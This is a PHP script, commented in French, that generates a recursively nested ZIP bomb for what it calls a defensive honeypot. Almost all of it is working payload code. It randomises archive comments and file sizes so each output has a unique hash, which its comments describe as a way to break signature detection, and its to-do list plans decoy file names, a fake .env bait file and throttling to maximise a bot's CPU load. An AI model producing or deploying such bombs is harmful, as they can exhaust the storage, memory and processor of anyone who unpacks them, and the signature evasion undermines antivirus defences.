<?php
/**
 * Zipbomb.php — PHP 8.4
 * ßeta 0.0001 - 08/06/2026
 * Génère un ZIP récursivement imbriqué à des fins défensives (honeypot).
 * Chaque génération produit un fichier unique
 * —> tailles et hashs non reproductibles.
 *
 * Usage: php zipbomb.php n_levels out.zip [n_copies] [dummy_mb]
 *
 * n_levels  : profondeur d'imbrication (7-8 recommandé)
 * out.zip   : fichier de sortie
 * n_copies  : copies par niveau (défaut 10)
 * dummy_mb  : taille de base du fichier source en MB (défaut 1)
 *
 * Taille décompressée ≈ dummy_mb × n_copies^n_levels
 *
 * À venir :
 * - Nommer les entrées avec des noms réalistes (backup_2024.zip, db.sql.zip...)
 * - Ajouter un fichier leurre en niveau 1 (.env factice, README.txt)
 * - Varier le niveau de compression par entrée (CM_DEFLATE vs CM_BZIP2)
 * - Régénérer périodiquement via cron pour renouveler le hash
 * - Logger User-Agent + headers complets pour enrichir la blocklist fail2ban
 * - Throttler le transfert dans honeypot.php pour maximiser le CPU bot
 */

if ($argc < 3) {
    exit("Usage: php zipbomb.php n_levels out.zip [n_copies] [dummy_mb]\n");
}

$n_levels     = (int) $argv[1];
$out_zip_file = $argv[2];
$n_copies     = (int) ($argv[3] ?? 10);
$dummy_mb     = (int) ($argv[4] ?? 1);
$start        = microtime(true);

/**
 * Génère un commentaire hex de longueur aléatoire entre 29 et 256 octets.
 * Taille et contenu variables — casse les signatures hash et taille fixe.
 */
function random_comment(): string {
    return bin2hex(random_bytes(random_int(29, 256)));
}

// --- Niveau 1 : fichier source ---

$dummy = 'dummy.txt';

// Offset aléatoire 512–1023 octets — taille mini garantie, jamais ronde ni reproductible
$offset = random_int(512, 1023);
file_put_contents($dummy, str_repeat('0', 1024 * 1024 * $dummy_mb + $offset));

// Premier ZIP — contient uniquement le dummy
$zf = new ZipArchive();
$zf->open('1.zip', ZipArchive::CREATE);
$zf->addFile($dummy, 'dummy.txt');
$zf->setCompressionIndex(0, ZipArchive::CM_DEFLATE);
$zf->setArchiveComment(random_comment());   // fingerprint unique niveau 1
$zf->close();
unlink($dummy);                             // dummy plus nécessaire

// --- Niveaux suivants : imbrication récursive ---

$decompressed_size = $dummy_mb;
for ($i = 1; $i <= $n_levels; $i++) {
    $infile  = "$i.zip";
    $outfile = ($i + 1) . '.zip';
    $stem    = pathinfo($infile, PATHINFO_FILENAME);
    $ext     = pathinfo($infile, PATHINFO_EXTENSION);

    $zf = new ZipArchive();
    $zf->open($outfile, ZipArchive::CREATE);
    $zf->setArchiveComment(random_comment());       // fingerprint unique par niveau

    // Ajoute n_copies fois le ZIP précédent sous des noms distincts.
    // Pas de copie physique — addFile() avec alias interne suffit.
    for ($j = 0; $j < $n_copies; $j++) {
        $zf->addFile($infile, "$stem-$j.$ext");
        $zf->setCompressionIndex($j, ZipArchive::CM_DEFLATE);
        $zf->setCommentIndex($j, random_comment()); // taille entrée non reproductible
    }
    $zf->close();
    unlink($infile);                                // libère l'espace immédiatement

    $decompressed_size *= $n_copies;
}

// --- Finalisation ---

if (file_exists($out_zip_file)) unlink($out_zip_file);
rename(($n_levels + 1) . '.zip', $out_zip_file);

printf("Copies/niveau : %d\n",    $n_copies);
printf("Dummy         : %d MB + %d octets\n", $dummy_mb, $offset);
printf("Compressed    : %.2f KB\n", filesize($out_zip_file) / 1024);
printf("Decompressed  : %.2f GB\n", $decompressed_size / 1024);
printf("Time          : %.2fs\n",   microtime(true) - $start);